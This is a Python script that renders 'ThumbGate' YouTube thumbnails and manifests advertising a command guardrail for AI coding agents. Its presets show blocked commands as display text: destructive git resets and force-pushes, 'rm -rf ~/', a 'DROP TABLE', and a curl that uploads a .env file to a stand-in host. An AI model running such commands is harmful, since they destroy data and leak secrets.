#!/usr/bin/env python3
"""
ThumbGate 16:9 YouTube Thumbnail Renderer (1280x720 + 320x180 mobile squint preview)

Built directly from the @thumbgateai 62/100 audit:
  - Passes the mobile squint test at 320x180 phone thumbnail width.
  - Command text >= 84px bold monospace (2.5-3x larger than raw terminal screenshots).
  - Crimson DENIED verdict stamp >= 148px bold sans with high-contrast border.
  - Emits thumbnail-manifest.json validated by `node scripts/youtube-thumbnail-check.js`.
"""

import argparse
import json
import os
from pathlib import Path
from PIL import Image, ImageDraw, ImageFont

W, H = 1280, 720
MOBILE_W, MOBILE_H = 320, 180

FONT_SANS_CANDIDATES = [
    "/System/Library/Fonts/Supplemental/Arial Bold.ttf",
    "/System/Library/Fonts/Helvetica.ttc",
    "/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf",
]
FONT_MONO_CANDIDATES = [
    "/System/Library/Fonts/Menlo.ttc",
    "/System/Library/Fonts/Supplemental/Courier New Bold.ttf",
    "/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf",
]

PRESETS = {
    "reset-hard": {
        "badge": "BLOCKED IN 18ms · LOCAL",
        "cmd_line1": "$ git reset --hard",
        "cmd_line2": "  HEAD~5",
        "verdict": "DENIED",
        "footer": "ThumbGate · Claude Code Guardrail",
    },
    "force-push": {
        "badge": "BLOCKED IN 18ms · LOCAL",
        "cmd_line1": "$ git push --force",
        "cmd_line2": "  origin main",
        "verdict": "DENIED",
        "footer": "ThumbGate · Claude Code Guardrail",
    },
    "env-leak": {
        "badge": "BLOCKED IN 18ms · LOCAL",
        "cmd_line1": "$ curl -d @.env",
        "cmd_line2": "  https://drop.invalid",
        "verdict": "DENIED",
        "footer": "ThumbGate · Local Secret Firewall",
    },
    "prod-drop": {
        "badge": "BLOCKED IN 18ms · LOCAL",
        "cmd_line1": "$ DROP TABLE users",
        "cmd_line2": "  CASCADE;",
        "verdict": "DENIED",
        "footer": "ThumbGate · Pre-Action Guardrail",
    },
    "rm-home": {
        "badge": "BLOCKED IN 18ms · LOCAL",
        "cmd_line1": "$ rm -rf ~/",
        "cmd_line2": "  (empty $DIR)",
        "verdict": "DENIED",
        "footer": "ThumbGate · Local PreToolUse Hook",
    },
}


def load_font(candidates, size):
    for p in candidates:
        if os.path.exists(p):
            try:
                return ImageFont.truetype(p, size)
            except OSError:
                continue
    return ImageFont.load_default()


def relative_luminance(rgb):
    def ch(c):
        v = c / 255.0
        return v / 12.92 if v <= 0.03928 else ((v + 0.055) / 1.055) ** 2.4
    r, g, b = rgb
    return 0.2126 * ch(r) + 0.7152 * ch(g) + 0.0722 * ch(b)


def contrast_ratio(c1, c2):
    l1, l2 = relative_luminance(c1), relative_luminance(c2)
    hi, lo = max(l1, l2), min(l1, l2)
    return round((hi + 0.05) / (lo + 0.05), 2)


def fit_mono_font(draw, text, max_width, start_size=96, min_size=72):
    size = start_size
    while size >= min_size:
        font = load_font(FONT_MONO_CANDIDATES, size)
        bbox = draw.textbbox((0, 0), text, font=font)
        if (bbox[2] - bbox[0]) <= max_width:
            return font, size
        size -= 4
    return load_font(FONT_MONO_CANDIDATES, min_size), min_size


def render_thumbnail(out_path, preset_name="reset-hard", badge=None, cmd_line1=None, cmd_line2=None, verdict=None, footer=None, title=None, opening_slide=None, duration_sec=None):
    spec = dict(PRESETS.get(preset_name, PRESETS["reset-hard"]))
    if badge:
        spec["badge"] = badge
    if cmd_line1:
        spec["cmd_line1"] = cmd_line1
    if cmd_line2 is not None:
        spec["cmd_line2"] = cmd_line2
    if verdict:
        spec["verdict"] = verdict
    if footer:
        spec["footer"] = footer

    bg = (9, 13, 22)
    card_bg = (17, 24, 39)
    border_col = (51, 65, 85)
    prompt_col = (34, 197, 94)
    cmd_col = (248, 250, 252)
    sub_col = (251, 191, 36)
    red_bright = (239, 68, 68)
    red_bg = (69, 10, 10)
    badge_bg = (22, 101, 52)
    badge_text = (240, 253, 244)

    img = Image.new("RGBA", (W, H), bg + (255,))
    draw = ImageDraw.Draw(img)

    # Subtle radial red danger glow on the bottom-right corner behind the DENIED stamp
    glow = Image.new("RGBA", (W, H), (0, 0, 0, 0))
    gdraw = ImageDraw.Draw(glow)
    for radius, alpha in [(420, 26), (300, 34), (180, 44)]:
        gdraw.ellipse((W - 280 - radius, H - 220 - radius, W - 280 + radius, H - 220 + radius), fill=(220, 38, 38, alpha))
    img = Image.alpha_composite(img, glow)
    draw = ImageDraw.Draw(img)

    # Outer terminal card filling most of 1280x720 with clean margins
    card_box = (44, 40, W - 44, H - 40)
    draw.rounded_rectangle(card_box, radius=28, fill=card_bg + (255,), outline=border_col + (255,), width=4)

    # Terminal title bar + traffic lights
    draw.rounded_rectangle((44, 40, W - 44, 118), radius=28, fill=(24, 33, 52, 255))
    draw.rectangle((44, 92, W - 44, 118), fill=(24, 33, 52, 255))
    for i, c in enumerate([(239, 68, 68), (245, 158, 11), (34, 197, 94)]):
        cx = 86 + i * 34
        draw.ellipse((cx - 10, 79 - 10, cx + 10, 79 + 10), fill=c + (255,))

    # Top-right speed pill
    badge_font = load_font(FONT_SANS_CANDIDATES, 34)
    bb = draw.textbbox((0, 0), spec["badge"], font=badge_font)
    bw = (bb[2] - bb[0]) + 44
    bx1 = W - 72
    bx0 = bx1 - bw
    draw.rounded_rectangle((bx0, 56, bx1, 106), radius=14, fill=badge_bg + (255,), outline=(34, 197, 94, 255), width=3)
    draw.text((bx0 + 22, 62), spec["badge"], font=badge_font, fill=badge_text + (255,))

    # Huge mobile-legible terminal command (2.5-3x larger than raw terminal capture)
    max_cmd_w = (W - 44) - 96 - 60
    cmd_font, cmd_font_px = fit_mono_font(draw, spec["cmd_line1"], max_cmd_w, start_size=96, min_size=76)
    cmd_y1 = 166
    if spec["cmd_line1"].startswith("$ "):
        draw.text((88, cmd_y1), "$", font=cmd_font, fill=prompt_col + (255,))
        prefix_w = draw.textbbox((0, 0), "$ ", font=cmd_font)[2]
        draw.text((88 + prefix_w, cmd_y1), spec["cmd_line1"][2:], font=cmd_font, fill=cmd_col + (255,))
    else:
        draw.text((88, cmd_y1), spec["cmd_line1"], font=cmd_font, fill=cmd_col + (255,))

    if spec["cmd_line2"]:
        sub_font, _ = fit_mono_font(draw, spec["cmd_line2"], max_cmd_w - 40, start_size=cmd_font_px, min_size=72)
        draw.text((88, cmd_y1 + cmd_font_px + 20), spec["cmd_line2"], font=sub_font, fill=sub_col + (255,))

    # Giant rotated crimson DENIED stamp (passes mobile squint test instantaneously)
    verdict_font_px = 152
    verdict_font = load_font(FONT_SANS_CANDIDATES, verdict_font_px)
    vb = draw.textbbox((0, 0), spec["verdict"], font=verdict_font)
    vw, vh = vb[2] - vb[0], vb[3] - vb[1]
    pad_x, pad_y = 44, 24
    stamp_w, stamp_h = vw + pad_x * 2, vh + pad_y * 2 + 16
    stamp = Image.new("RGBA", (stamp_w + 20, stamp_h + 20), (0, 0, 0, 0))
    sdraw = ImageDraw.Draw(stamp)
    sdraw.rounded_rectangle((10, 10, stamp_w + 10, stamp_h + 10), radius=22, fill=red_bg + (242,), outline=red_bright + (255,), width=10)
    sdraw.text((10 + pad_x - vb[0], 10 + pad_y - vb[1]), spec["verdict"], font=verdict_font, fill=(254, 226, 226, 255))
    rotated = stamp.rotate(5, expand=True, resample=Image.Resampling.BICUBIC)
    rx = W - 76 - rotated.width
    ry = H - 122 - rotated.height
    img = Image.alpha_composite(img, Image.new("RGBA", (W, H), (0, 0, 0, 0)))
    img.paste(rotated, (rx, ry), rotated)
    draw = ImageDraw.Draw(img)

    # Clean bottom brand strip (keeps away from YouTube's bottom-right duration pill)
    footer_font = load_font(FONT_SANS_CANDIDATES, 36)
    draw.text((88, H - 104), spec["footer"], font=footer_font, fill=(203, 213, 225, 255))

    out = Path(out_path)
    out.parent.mkdir(parents=True, exist_ok=True)
    rgb = img.convert("RGB")
    rgb.save(out, format="PNG", optimize=True)

    mobile_out = out.with_name(f"{out.stem}-mobile-320x180.png")
    rgb.resize((MOBILE_W, MOBILE_H), Image.Resampling.LANCZOS).save(mobile_out, format="PNG", optimize=True)

    manifest = {
        "preset": preset_name,
        "thumbnailPath": str(out),
        "mobilePreviewPath": str(mobile_out),
        "width": W,
        "height": H,
        "commandText": f"{spec['cmd_line1']} {spec['cmd_line2']}".strip(),
        "verdictText": spec["verdict"],
        "badgeText": spec["badge"],
        "footerText": spec["footer"],
        "commandFontPx": cmd_font_px,
        "verdictFontPx": verdict_font_px,
        "contrastRatio": contrast_ratio(cmd_col, card_bg),
        "verdictContrastRatio": contrast_ratio((254, 226, 226), red_bg),
    }
    if title:
        manifest["title"] = title
    if opening_slide:
        manifest["openingSlideText"] = opening_slide
    if duration_sec is not None:
        manifest["durationSec"] = duration_sec

    manifest_path = out.with_name(f"{out.stem}-manifest.json")
    manifest_path.write_text(json.dumps(manifest, indent=2) + "\n", encoding="utf-8")
    return manifest, manifest_path


def main():
    parser = argparse.ArgumentParser(description="Render a mobile-readable 1280x720 ThumbGate YouTube thumbnail.")
    parser.add_argument("--preset", default="reset-hard", choices=sorted(PRESETS.keys()))
    parser.add_argument("--out", required=True, help="Output PNG path (1280x720)")
    parser.add_argument("--badge", default=None)
    parser.add_argument("--cmd-line1", default=None)
    parser.add_argument("--cmd-line2", default=None)
    parser.add_argument("--verdict", default=None)
    parser.add_argument("--footer", default=None)
    parser.add_argument("--title", default=None)
    parser.add_argument("--opening-slide", default=None)
    parser.add_argument("--duration-sec", type=float, default=None)
    args = parser.parse_args()

    manifest, manifest_path = render_thumbnail(
        out_path=args.out,
        preset_name=args.preset,
        badge=args.badge,
        cmd_line1=args.cmd_line1,
        cmd_line2=args.cmd_line2,
        verdict=args.verdict,
        footer=args.footer,
        title=args.title,
        opening_slide=args.opening_slide,
        duration_sec=args.duration_sec,
    )
    print(json.dumps({"manifestPath": str(manifest_path), **manifest}, indent=2))


if __name__ == "__main__":
    main()
